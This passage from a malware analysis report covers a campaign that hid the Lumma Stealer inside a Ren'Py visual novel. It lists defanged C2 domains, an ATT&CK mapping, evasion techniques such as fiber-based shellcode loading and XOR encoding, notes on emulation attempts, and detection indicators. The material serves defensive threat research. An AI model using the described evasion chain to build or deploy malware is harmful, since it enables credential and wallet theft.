| `pomelohgj[.]top` | .top |
| `scenarisacri[.]top` | .top |
| `jawdedmirror[.]run` | .run |
| `changeaie[.]top` | .top |
| `lonfgshadow[.]live` | .live |
| `liftally[.]top` | .top |
| `nighetwhisper[.]top` | .top |
| `salaccgfa[.]top` | .top |
| `zestmodp[.]top` | .top |
| `owlflright[.]digital` | .digital |
| `clarmodq[.]top` | .top |
| `piratetwrath[.]run` | .run |
| `hemispherexz[.]top` | .top |
| `quilltayle[.]live` | .live |
| `equatorf[.]run` | .run |
| `latitudert[.]live` | .live |
| `longitudde[.]digital` | .digital |
| `climatologfy[.]top` | .top |
| `starofliught[.]top` | .top |
| `explorebieology[.]run` | .run |

*Source: CISA/FBI Joint Advisory AA25-141B (May 21, 2025). STIX data: [AA25-141B STIX JSON](https://www.cisa.gov/sites/default/files/2025-05/AA25-141B-Threat-Actors-Deploy-LummaC2-Malware-to-Exfiltrate-Sensitive-Data-from-Organizations.stix_.json)*

</details>

---

## MITRE ATT&CK Mapping

| ID | Technique | Evidence |
|---|---|---|
| **T1204.002** | User Execution: Malicious File | Disguised as visual novel game |
| **T1036.005** | Masquerading: Match Legitimate Name | `pythonw.exe` → `crepectl.exe` |
| **T1027.002** | Software Packing | Triple encoding + XOR shellcode |
| **T1027.009** | Embedded Payloads | `resources.pak` inside game data |
| **T1140** | Deobfuscate/Decode Files | XOR + reverse-base64-zlib chain |
| **T1497.001** | System Checks (VM/Sandbox) | `planner/` module (30+ checks) |
| **T1059.006** | Python | Python 3.9 (dropper) + 3.14 (loader) |
| **T1106** | Native API | `VirtualAlloc`, `memcpy`, `CreateFiber` |
| **T1055.004** | Asynchronous Procedure Call (Fiber) | `CreateFiber` + `SwitchToFiber` |
| **T1218** | System Binary Proxy Execution | Signed pythonw.exe as LOLBin |
| **T1564.003** | Hidden Window | `SW_HIDE` + `DETACHED_PROCESS` |
| **T1622** | Debugger Evasion | NOP sled, `sleep()`, `cpu_count` check |
| **T1105** | Ingress Tool Transfer | ZIP extracted to `%TEMP%` |
| **T1547** | Boot/Logon Autostart (potential) | `log.exe` secondary payload |
| **T1071.001** | Application Layer Protocol: HTTP | LummaC2 POST-based C2 communication |
| **T1082** | System Information Discovery | Username/hostname hashing (anti-researcher) |
| **T1119** | Automated Collection | Browser credentials, cookies, crypto wallets |
| **T1217** | Browser Information Discovery | Chromium/Mozilla profile enumeration |

---

## Considerations and Conclusions

### Attack Sophistication Assessment

This malware demonstrates a **high level of sophistication** across multiple dimensions:

- **Social engineering**: The use of a complete Ren'Py game as a distribution vehicle, combined with delivery through a trusted emulation website, creates a lure that some sleepy users would not question.
- **Defense evasion**: The attack chain avoids writing executable code to disk (fileless execution via memory-only shellcode), uses Microsoft-signed binaries for execution, and employs fiber-based execution to evade EDR thread-monitoring heuristics.
- **Operational security**: The attacker uses multiple layers of encryption and encoding, randomized variable names, and corrupted marshaled bytecode to hinder analysis.
- **Modularity**: The `.key` file-based configuration system suggests this is a **builder/framework** where the attacker can swap payloads, keys, and executables without modifying the dropper code.

### Confirmed Malware Family

Public threat intelligence correlation confirmed this sample:

- **SHA256 `7123e1514b939b165985560057fe3c761440a9fff9783a3b84e861fd2888d4ab`** is indexed in ANY.RUN, FileScan.io, and VirusTotal with detections from multiple AV engines.
- **Campaign: "RenEngine"** - A 2025-2026 campaign documented by Kaspersky (`Trojan.Python.Agent.nb`), Offseq, and Cyderes that exploits the Ren'Py visual novel engine to distribute infostealers.
- **Loader: HijackLoader** - A modular loader that uses DLL side-loading and module stomping for payload delivery.
- **Payload: Lumma Stealer (LummaC2)** - A Malware-as-a-Service (MaaS) information stealer targeting browser credentials, cookies, cryptocurrency wallets, 2FA tokens, and session data. First appeared on Russian-language forums in 2022.
- **CISA/FBI Advisory: AA25-141B** (May 21, 2025) - "Threat Actors Deploy LummaC2 Malware to Exfiltrate Sensitive Data from Organizations." Provides STIX-formatted IOC lists with 115 known C2 domains.
- **Known C2 domain (campaign-specific):** `explorebieology[.]run`.
- **Geographic targeting:** Russia, Brazil, Turkey, Spain, Germany.
- **C2 infrastructure:** Lumma rotates C2 domains frequently, using TLDs `.shop`, `.top`, `.run`, `.digital`, `.live`, `.pw`, `.site`, `.world`, `.fun`, `.today`, `.icu`, `.bet` behind Cloudflare CDN. Some C2 addresses are resolved dynamically from Steam community profiles or Telegram channels as fallback.
- **LummaC2 behavior (per CISA):** Decrypts callback C2 domains at runtime, sends POST requests to find active C2, receives JSON-formatted commands for data theft. Includes a self-destruct failsafe that checks username/hostname hash against hardcoded values (`0x56CF7626` / `0xB09406C7`) - likely the malware author's own machine.

### Shellcode Emulation Attempts

Multiple emulation attempts were performed to decrypt the self-modifying shellcode:

1. **Unicorn Engine v2 (basic):** 99M instructions executed, 0 bytes modified in-place. The decoder writes to a dynamically calculated address, not in-place.
2. **Unicorn Engine v2 (tracked writes):** 199M instructions with memory write hooks. Only 1 byte written to the code region. The decoder target address (EDX=`0x00bfff9c`) was outside mapped memory.
3. **Unicorn Engine v2 (full memory + PEB/TEB):** 297M instructions with expanded memory mapping (4MB), auto-mapping of unmapped pages, and simulated TEB/PEB structures. The decoded content was written to dynamically allocated region but the decoder required additional API stubs (`VirtualAlloc` simulation) that pure Unicorn cannot provide.
4. **Speakeasy (Mandiant):** Installation succeeded but the bundled `unicorn==1.0.2` is incompatible with Python 3.12+ (`distutils`/`pkg_resources` removed). Would require Python 3.9-3.11 or a native Speakeasy build.

**Conclusion:** The shellcode employs anti-emulation techniques (dynamic address calculation, potential API-dependent decoding) that require full Windows API emulation (Speakeasy with compatible Python, or `scdbg` on Windows) rather than bare CPU emulation.

### Completeness of Analysis

The analysis achieved **full deobfuscation** of the attack chain from initial lure to shellcode loader - 6 out of 7 stages were fully decoded. The final shellcode payload stage (stage 7) was characterized structurally (decoder stub disassembly, size metrics, architecture identification) but not decrypted, as the XOR self-decrypting stub resists emulation without a full Windows environment simulation.

The analytical gap was compensated by **threat intelligence correlation**, which confirmed the malware family (LummaC2), active campaign (RenEngine), and provided 115 known C2 domains from the CISA/FBI advisory.

---

## Future Work

1. **Shellcode decryption** - Emulate with `speakeasy` on Python 3.9-3.11, or `scdbg` on a Windows VM, to fully decrypt the 194KB payload and extract:
   - Exact C2 domains/IPs for this specific sample
   - Implant configuration (sleep/jitter, user-agent, C2 protocol)
   - Cobalt Strike watermark or Lumma build ID

2. **Dynamic analysis** - Execute in ANY.RUN or Cape Sandbox to:
   - Capture actual C2 traffic (POST requests, JSON commands)
   - Identify data exfiltration targets
   - Observe runtime persistence mechanisms

3. **steamapi.pyc reverse engineering** - Decompile with Python 3.9 + `decompyle3` to reveal potential additional stealer logic.

4. **YARA rule development** - Detection signatures based on:
   - XOR key `TqDLmrBbmyw` in `.key` file format
   - `qcbgcbyi` function name in ASAR files
   - Fiber-based shellcode loader pattern
   - NOP sled + XOR decoder stub byte signature
